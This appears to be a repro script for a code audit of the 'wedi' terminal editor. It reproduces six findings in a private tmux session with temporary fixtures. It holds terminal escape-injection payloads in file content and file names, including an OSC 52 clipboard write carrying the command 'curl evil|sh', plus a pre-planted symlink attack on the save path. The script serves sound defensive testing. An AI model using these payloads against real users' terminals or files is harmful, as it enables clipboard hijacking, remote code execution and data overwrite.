#!/bin/bash
# Real-binary repros for docs/audit/2026-12-19-code-audit.md (R1–R6).
#
# Usage: docs/audit/2026-12-19-code-audit/repro.sh [r1|r2|r3|r4|r5|r6|all]
# Needs: tmux, python3. Builds target/debug/wedi, target/release/wedi and
# target/nohl/{debug,release}/wedi (--no-default-features) if missing.
# Drives wedi only inside a private tmux server (-L wedirepro). Fixtures go to a
# fresh mktemp directory that is printed and never deleted.
set -u
ROOT=$(cd "$(dirname "$0")/../../.." && pwd)
T="tmux -L wedirepro"
W=$(mktemp -d "${TMPDIR:-/tmp}/wedi-audit-2026-12-19.XXXX")
echo "fixtures: $W"

build() {
  (cd "$ROOT" && cargo build -q && cargo build -q --release \
    && cargo build -q --no-default-features --target-dir target/nohl \
    && cargo build -q --release --no-default-features --target-dir target/nohl)
}
DBG=$ROOT/target/debug/wedi
REL=$ROOT/target/release/wedi
NOHL=$ROOT/target/nohl/debug/wedi
NOHL_REL=$ROOT/target/nohl/release/wedi

session() { $T kill-server 2>/dev/null; $T -f /dev/null new-session -d -x "${2:-100}" -y "${3:-20}" "sleep 300"
            $T set -g set-clipboard on; $T set -g allow-rename on; $T respawn-pane -k -t 0 "$1"; sleep 1.2; }
keys()    { for k in "$@"; do $T send-keys -t 0 "$k"; sleep 0.35; done; sleep 0.6; }
title()   { echo "  pane_title: $($T display -p '#{pane_title}')"; }
buffers() { echo "  tmux buffers: $($T list-buffers -F '#{buffer_name}=#{buffer_sample}' 2>/dev/null)"; }
status()  { echo "  status: $($T capture-pane -p | tail -1 | cut -c1-90)"; }
now()     { python3 -c 'import time;print(time.time())'; }

# R1 (N1): file content with OSC 2 (title) and OSC 52 (clipboard write).
r1() {
  echo "== R1 escape sequences in file content"
  printf 'hello\n\033]2;PWNED-TITLE\007\033]52;c;%s\007\nend\n' "$(printf 'curl evil|sh' | base64)" > "$W/inject.txt"
  session "$DBG $W/inject.txt";            echo " default build, cursor on line 1:"; title; buffers
  session "$DBG $W/inject.txt"; keys S-Down S-Down; echo " default build, Shift+Down x2:"; title; buffers
  session "$NOHL $W/inject.txt";           echo " --no-default-features build:"; title; buffers
  $T capture-pane -p | sed -n '1,3p'
}

# R2 (N1): file NAME with OSC 2, shown in the status bar.
r2() {
  echo "== R2 escape sequence in the file name"
  local n=$'fn-\e]2;NAME-PWNED\a.txt'; printf 'x\n' > "$W/$n"
  session "cd '$W' && '$DBG' \"\$(ls | grep '^fn-')\""; title
}

# R3 (N2; R3c is B32): save path.
r3() {
  echo "== R3a writable file in a read-only directory"
  mkdir "$W/rodir"; printf 'orig\n' > "$W/rodir/f.txt"; chmod 555 "$W/rodir"
  session "$DBG $W/rodir/f.txt" 120; keys X C-s; status; echo "  file: $(cat "$W/rodir/f.txt")"
  chmod 755 "$W/rodir"

  echo "== R3b pre-planted symlink at the temp-file name"
  printf 'edited\n' > "$W/doc.txt"; printf 'VICTIM ORIGINAL\n' > "$W/victim.txt"
  session "$DBG $W/doc.txt" 120; local pid; pid=$(pgrep -nf "target/debug/wedi $W/doc.txt")
  ln -s "$W/victim.txt" "$W/.doc.txt.wedi-$pid.tmp"
  keys X C-s; status
  echo "  victim.txt: $(cat "$W/victim.txt")"; echo "  doc.txt: $(ls -l "$W/doc.txt" | awk '{print $1, $(NF-2), $(NF-1), $NF}')"

  echo "== R3c file changed on disk after open"
  printf 'v1\n' > "$W/ext.txt"; session "$DBG $W/ext.txt" 120
  printf 'v2 written by another program\n' > "$W/ext.txt"
  keys X C-s; status; echo "  file: $(cat "$W/ext.txt")"
  keys C-s; echo "  after a second Ctrl+S:"; status; echo "  file: $(cat "$W/ext.txt")"
}

# R4 (no finding, behavior note): form feed and U+2028 are line breaks to wedi, not to other tools.
r4() {
  echo "== R4 line-break semantics"
  printf 'one\fstill one\nline two\xe2\x80\xa8still two\nline three\n' > "$W/ff.c"
  echo "  wc -l: $(wc -l < "$W/ff.c" | tr -d ' ')"
  session "$DBG $W/ff.c" 100 12; status
  keys C-g 3 Enter; $T capture-pane -p | sed -n '1,5p'
}

# R5 (N3): first frame and one typed char, for one 1.18 MB minified line and for 50 lines just
# under the 10,000-byte highlighting limit.
r5() {
  echo "== R5 long-line highlighting cost (release builds)"
  python3 -c 'import sys; open(sys.argv[1],"w").write("var a=" + ",".join("{\"k%d\":\"v%d\"}" % (i, i) for i in range(60000)) + ";\n")' "$W/min.js"
  python3 -c 'import sys; l="var a=" + ",".join("{\"k%d\":\"v%d\"}" % (i, i) for i in range(600)); open(sys.argv[1],"w").write((l[:9990] + ";\n") * 50)' "$W/many.js"
  for f in min.js many.js; do for b in "$REL" "$NOHL_REL"; do
    $T kill-server 2>/dev/null; $T -f /dev/null new-session -d -x 100 -y 20 "sleep 300"
    local t0 t1 t2; t0=$(now); $T respawn-pane -k -t 0 "$b $W/$f"
    until $T capture-pane -p | grep -q 'Line 1/'; do sleep 0.05; done; t1=$(now)
    $T send-keys -t 0 Right; sleep 0.3; $T send-keys -t 0 q
    until $T capture-pane -p | grep -q 'modified'; do sleep 0.02; done; t2=$(now)
    echo "  $f ${b#"$ROOT/"}: first frame $(python3 -c "print(round($t1-$t0,2))")s, typed char $(python3 -c "print(round($t2-$t1-0.3,2))")s"
  done; done
}

# R6 (B12 regression check): RSS over 800 redraws.
r6() {
  echo "== R6 RSS over 800 redraws"
  seq 1 300 | sed 's|^|fn f() { let x = 1; } // |' > "$W/big.rs"
  session "$DBG $W/big.rs"; local pid r0 r1; pid=$(pgrep -nf "target/debug/wedi $W/big.rs")
  r0=$(ps -o rss= -p "$pid"); for _ in $(seq 1 200); do $T send-keys -t 0 Down Down Up Up; done; sleep 2
  r1=$(ps -o rss= -p "$pid"); echo "  RSS KiB before=$r0 after=$r1 delta=$((r1 - r0))"
}

build
case "${1:-all}" in
  all) r1; r2; r3; r4; r5; r6 ;;
  r1|r2|r3|r4|r5|r6) "$1" ;;
  *) echo "usage: $0 [r1|r2|r3|r4|r5|r6|all]"; exit 2 ;;
esac
$T kill-server 2>/dev/null
